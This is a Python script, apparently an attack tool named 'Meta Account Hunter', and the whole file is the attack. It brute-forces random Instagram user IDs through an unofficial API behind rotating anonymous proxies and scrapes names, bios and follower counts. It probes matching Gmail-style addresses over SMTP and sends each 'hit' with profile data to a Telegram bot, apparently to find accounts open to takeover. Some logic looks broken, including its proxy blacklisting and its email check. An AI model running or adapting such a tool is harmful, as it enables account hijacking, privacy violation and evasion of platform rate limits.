import requests
import random
import json
import string
import os
import sys
import time
import smtplib
from dns import resolver
from threading import Thread, Timer
import pandas as pd
from rich.console import Console
from rich.panel import Panel
from rich.live import Live
from rich.table import Table

class MetaHunter:
    def __init__(self):
        self.console = Console()
        self.hits = 0
        self.bad_insta = 0
        self.bad_email = 0
        self.good_ig = 0
        self.info_insta = {}
        self.total_checked = 0
        self.proxies = []  # Proxy pool
        self.blacklist = set()  # Failed proxies
        self.min_followers = 0
        self.paused = False
        self.domains = ['gmail.com']
        self.hits_data = []
        self.chaos_mode = False  # Wild mode flag
        self.proxy_refresh_interval = 300  # 5 minutes in seconds

        # Logo and year ranges (unchanged)
        self.LOGO = """
███╗ ███╗███████╗████████╗ █████╗
████╗ ████║██╔════╝╚══██╔══╝██╔══██╗
██╔████╔██║█████╗ ██║ ███████║
██║╚██╔╝██║██╔══╝ ██║ ██╔══██║
██║ ╚═╝ ██║███████╗ ██║ ██║ ██║
╚═╝ ╚═╝╚══════╝ ╚═╝ ╚═╝ ╚═╝
        """
        self.YEAR_RANGES = {
            '1': (10000, 17699999),  # 2011
            '2': (17699999, 263014407),  # 2012
            '3': (263014407, 361365133),  # 2013
            '4': (361365133, 1629010000),  # 2014
            '5': (1629010000, 2500000000),  # 2015
            '6': (2500000000, 3713668786),  # 2016
            '7': (3713668786, 5699785217),  # 2017
            '8': (5699785217, 8597939245),  # 2018
            '9': (8597939245, 21254029834),  # 2019
            '0': (10000, 21254029834)  # 2011-2019
        }

    def fetch_proxies_from_api(self):
        """Fetch fresh proxies from GimmeProxy API (fallback to PubProxy if needed)."""
        proxies_fetched = []
        try:
            # Primary: GimmeProxy API (free, random anonymous HTTP proxies)
            for _ in range(10):  # Fetch 10 proxies
                response = requests.get("https://gimmeproxy.com/api/getProxy?protocol=http&anonymityLevel=1")
                if response.status_code == 200:
                    data = response.json()
                    proxy = f"http://{data['ip']}:{data['port']}"
                    if proxy not in self.blacklist:
                        proxies_fetched.append(proxy)

            # Wild fallback if chaos mode and low proxies
            if self.chaos_mode and len(proxies_fetched) < 5:
                response = requests.get("http://pubproxy.com/api/proxy?limit=5&format=txt&type=http")
                if response.status_code == 200:
                    additional = response.text.splitlines()
                    proxies_fetched.extend([f"http://{p}" for p in additional if p not in self.blacklist])

            self.proxies.extend(proxies_fetched)
            self.console.print(f"[bold green]Fetched {len(proxies_fetched)} new proxies from API![/]")
        except Exception as e:
            self.console.print(f"[bold red]Proxy API fetch failed: {e}. Using existing pool.[/]")
        finally:
            # Schedule next fetch
            Timer(self.proxy_refresh_interval, self.fetch_proxies_from_api).start()

    def get_proxy(self):
        """Get a random working proxy, rotate if in chaos mode."""
        if not self.proxies:
            return None
        proxy = random.choice(self.proxies)
        if self.chaos_mode and random.random() < 0.3:  # 30% chance to force rotate in chaos mode
            self.proxies.pop(self.proxies.index(proxy))  # Remove and rotate
            proxy = random.choice(self.proxies) if self.proxies else None
        return {"http": proxy, "https": proxy} if proxy else None

    def generate_stats_table(self):
        table = Table(title="Live Hunt Statistics", border_style="cyan")
        table.add_column("Status", style="magenta")
        table.add_column("Count", style="white", justify="right")
        table.add_row("[bold green]Hits (Available Email)[/]", f"[bold green]{self.hits}[/]")
        table.add_row("[bold yellow]Good IG (Email Sent)[/]", f"[bold yellow]{self.good_ig}[/]")
        table.add_row("[bold red]Bad Email[/]", f"[bold red]{self.bad_email}[/]")
        table.add_row("[bold bright_black]Invalid IG[/]", f"[bold bright_black]{self.bad_insta}[/]")
        table.add_row("Total Checked", str(self.total_checked))
        table.add_row("[bold purple]Active Proxies[/]", f"[bold purple]{len(self.proxies)}[/]")
        return Panel(table, expand=False, border_style="blue")

    def send_telegram_message(self, message_text, profile_pic_url=None):
        try:
            if profile_pic_url:
                url = f"https://api.telegram.org/bot{self.token}/sendPhoto"
                payload = {'chat_id': self.chat_id, 'photo': profile_pic_url, 'caption': message_text, 'parse_mode': 'Markdown'}
            else:
                url = f"https://api.telegram.org/bot{self.token}/sendMessage"
                payload = {'chat_id': self.chat_id, 'text': message_text, 'parse_mode': 'Markdown'}
            requests.get(url, params=payload, timeout=5)
        except Exception as e:
            self.console.print(f"[bold red]Error sending to Telegram: {e}[/]")

    def log_hit(self, username, domain, user_info):
        self.hits += 1
        pk = user_info.get('pk', 'N/A')
        full_name = user_info.get('full_name', 'N/A')
        followers = user_info.get('follower_count', 'N/A')
        following = user_info.get('following_count', 'N/A')
        media_count = user_info.get('media_count', 'N/A')
        is_private = user_info.get('is_private', 'N/A')
        bio = user_info.get('biography', 'N/A')
        is_verified = user_info.get('is_verified', 'No')
        profile_pic_url = user_info.get('profile_pic_url_hd') or user_info.get('profile_pic_url', None)

        if int(followers) < self.min_followers:
            self.console.print(f"[bold yellow]Skipped {username} (followers: {followers} < {self.min_followers})[/]")
            return

        message = f"""
*🎯 New Hit Found! 🎯*

*👤 Username:* `{username}`
*📧 Email:* `{username}@{domain}`
*🔗 URL:* [instagram.com/{username}](https://www.instagram.com/{username})

---

*📊 Account Info*
---
*👑 Full Name:* `{full_name}`
*🆔 User ID:* `{pk}`
*👥 Followers:* `{followers}`
*👣 Following:* `{following}`
*📸 Posts:* `{media_count}`
*🔒 Private:* `{is_private}`
*✅ Verified:* `{is_verified}`
*📝 Bio:* `{bio}`

*🤖 Bot by @rdpfreebot*
*👨💻 Profile: instagram.com/hackeralok2.0*
        """

        file_output = f"""
------------------ HIT ------------------
Username: {username}
Email: {username}@{domain}
URL: https://www.instagram.com/{username}
--- Account Info ---
Full Name: {full_name}
User ID: {pk}
Followers: {followers}
Following: {following}
Posts: {media_count}
Private: {is_private}
Verified: {is_verified}
Bio: {bio}
-----------------------------------------
        """
        with open("hits.txt", "a", encoding="utf-8") as f:
            f.write(file_output)

        self.hits_data.append({
            'Username': username, 'Email': f"{username}@{domain}", 'User ID': pk, 'Full Name': full_name,
            'Followers': followers, 'Following': following, 'Posts': media_count, 'Private': is_private,
            'Verified': is_verified, 'Bio': bio
        })
        pd.DataFrame(self.hits_data).to_csv("hits.csv", index=False)

        self.send_telegram_message(message, profile_pic_url)

    def verify_email(self, email):
        try:
            domain = email.split('@')[1]
            mx_records = resolver.resolve(domain, 'MX')
            mx_host = str(mx_records.exchange).rstrip('.')
            server = smtplib.SMTP(mx_host, timeout=10)
            server.helo()
            code, _ = server.vrfy(email)
            server.quit()
            return code == 250
        except Exception as e:
            self.console.print(f"[bold red]Email verify failed for {email}: {e}[/]")
            return False

    def check_email_availability(self, username, user_info):
        for domain in self.domains:
            email = f"{username}@{domain}"
            if self.verify_email(email):
                self.log_hit(username, domain, user_info)
            else:
                self.bad_email += 1

    def check_instagram_user(self, user_id):
        self.total_checked += 1
        try:
            lsd = ''.join(random.choices(string.ascii_letters + string.digits, k=32))
            data = {"lsd": lsd, "variables": json.dumps({"id": user_id, "render_surface": "PROFILE"}), "doc_id": "25618261841150840"}
            proxy = self.get_proxy()
            response = requests.post("https://www.instagram.com/api/graphql", headers={"X-FB-LSD": lsd}, data=data, timeout=5, proxies=proxy)
            user_data = response.json().get('data', {}).get('user')
            if user_data and user_data.get('username'):
                username = user_data.get('username')
                self.info_insta[username] = user_data
                self.good_ig += 1
                self.check_email_availability(username, user_data)
            else:
                self.bad_insta += 1
        except Exception as e:
            self.bad_insta += 1
            if proxy:
                bad_proxy = list(proxy.values())
                self.blacklist.add(bad_proxy)
                if bad_proxy in self.proxies:
                    self.proxies.remove(bad_proxy)
            self.console.print(f"[bold red]Error checking IG (bad proxy?): {e}[/]")

    def pause_handler(self):
        while True:
            input()
            self.paused = not self.paused
            status = "paused" if self.paused else "resumed"
            self.console.print(f"[bold yellow]Hunting {status}! Press Enter to toggle.[/]")

    def start_hunting(self):
        min_id, max_id = self.selected_range
        with Live(self.generate_stats_table(), refresh_per_second=4, console=self.console) as live:
            while True:
                if self.paused:
                    time.sleep(1)
                    continue
                user_id = random.randrange(min_id, max_id)
                self.check_instagram_user(user_id)
                live.update(self.generate_stats_table())
                delay = random.uniform(0.5, 2) if not self.chaos_mode else random.uniform(0, 5)  # Wilder delay in chaos mode
                time.sleep(delay)

    def run(self):
        os.system('cls' if os.name == 'nt' else 'clear')
        self.console.print(Panel(self.LOGO, border_style="bold blue"))
        self.console.print(Panel("[bold white]Welcome to the Meta Account Hunter (Wild Edition) by @hackeralok2.0[/]", title="--[bold cyan]CONFIG[/]--", border_style="green"))
        self.chat_id = self.console.input("[bold]Enter Your Telegram Chat ID: [/]")
        self.token = self.console.input("[bold]Enter Your Telegram Bot Token: [/]")
        domains_input = self.console.input("[bold]Enter domains (comma-separated, e.g., gmail.com,yahoo.com): [/]") or "gmail.com"
        self.domains = [d.strip() for d in domains_input.split(',')]
        self.min_followers = int(self.console.input("[bold]Min followers for hit (0 for no filter): [/]") or 0)
        self.thread_count = int(self.console.input("[bold]Number of threads (default 50): [/]") or 50)
        chaos_input = self.console.input("[bold]Enable Chaos Mode? (y/n, for wild rotations): [/]").lower() == 'y'
        self.chaos_mode = chaos_input
        if self.chaos_mode:
            self.console.print("[bold purple]Chaos Mode Activated! Expect unpredictable rotations 💀[/]")

        # Start auto-proxy fetching
        self.fetch_proxies_from_api()  # Initial fetch

        self.console.print(Panel("""
[bold]1[/] - 2011
[bold]2[/] - 2012
[bold]3[/] - 2013
[bold]4[/] - 2014
[bold]5[/] - 2015
[bold]6[/] - 2016
[bold]7[/] - 2017
[bold]8[/] - 2018
[bold]9[/] - 2019
[bold]0[/] - All Years (2011-2019)
        """, title="--[bold cyan]SELECT YEAR[/]--", border_style="green"))
        choice = self.console.input("[bold]Enter your choice (0-9): [/]")
        if choice in self.YEAR_RANGES:
            self.selected_range = self.YEAR_RANGES[choice]
        else:
            self.console.print("[bold red]Invalid choice. Exiting.[/]")
            sys.exit()

        pause_thread = Thread(target=self.pause_handler, daemon=True)
        pause_thread.start()

        threads = []
        for _ in range(self.thread_count):
            thread = Thread(target=self.start_hunting)
            threads.append(thread)
            thread.start()
        for t in threads:
            t.join()

if __name__ == "__main__":
    hunter = MetaHunter()
    hunter.run()
